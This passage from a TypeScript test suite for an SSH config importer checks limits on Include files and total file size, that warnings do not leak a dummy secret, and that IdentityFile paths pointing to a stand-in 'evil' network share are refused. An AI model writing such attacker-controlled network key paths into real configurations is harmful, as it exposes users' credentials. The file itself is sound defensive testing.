            files[`${HOME}/.ssh/c/${String(i).padStart(3, '0')}`] = `Host c${i}\n`
        }
        const result = restricted('Include a/*\nInclude b/*\nInclude c/*\n', files)
        // the main file counts as one of the 200
        assert.equal(result.profiles.length, 199)
        assert.ok(result.warnings.includes('An Include matches 150 files, only the first 100 are read'))
        assert.ok(result.warnings.some(x => x.includes('Too many nested Include')))
        assert.equal(run('Include a/*\nInclude b/*\nInclude c/*\n', files).profiles.length, 450)
    })

    it('stops when the included files are too large together', () => {
        const big = `# ${'x'.repeat(3 * 1024 * 1024)}\nHost `
        const files: Record<string, string> = {}
        for (let i = 0; i < 8; i++) {
            files[`${HOME}/.ssh/big/${i}`] = `${big}big${i}\n`
        }
        const result = restricted('Include big/*\n', files)
        assert.equal(result.profiles.length, 5)
        assert.ok(result.warnings.some(x => x.includes('too large together')))
    })

    it('does not take a key from a network path', () => {
        const result = restricted('Host a\n  IdentityFile //evil/share/key\n  IdentityFile ~/.ssh/id_work\nHost b\n  IdentityFile \\\\evil\\share\\key\n', {}, {})
        const all = byName(result.profiles)
        assert.deepEqual(all.a.options.privateKeys, ['/home/me/.ssh/id_work'])
        assert.equal(all.b.options.privateKeys, undefined)
        assert.deepEqual(result.warnings, ['IdentityFile on a network path is not read from added files: a, b'])
    })
})

describe('ssh config import: messages', () => {
    it('names a file that cannot be parsed without quoting it', () => {
        const secret = 'hunter2-S3cret'
        const result = run(`Host a\n  User "${secret}\n`)
        for (const warning of result.warnings) {
            assert.ok(!warning.includes(secret), warning)
        }
        if (result.warnings.length) {
            assert.deepEqual(result.warnings, [`Could not parse ${CONFIG}`])
        }
    })
})
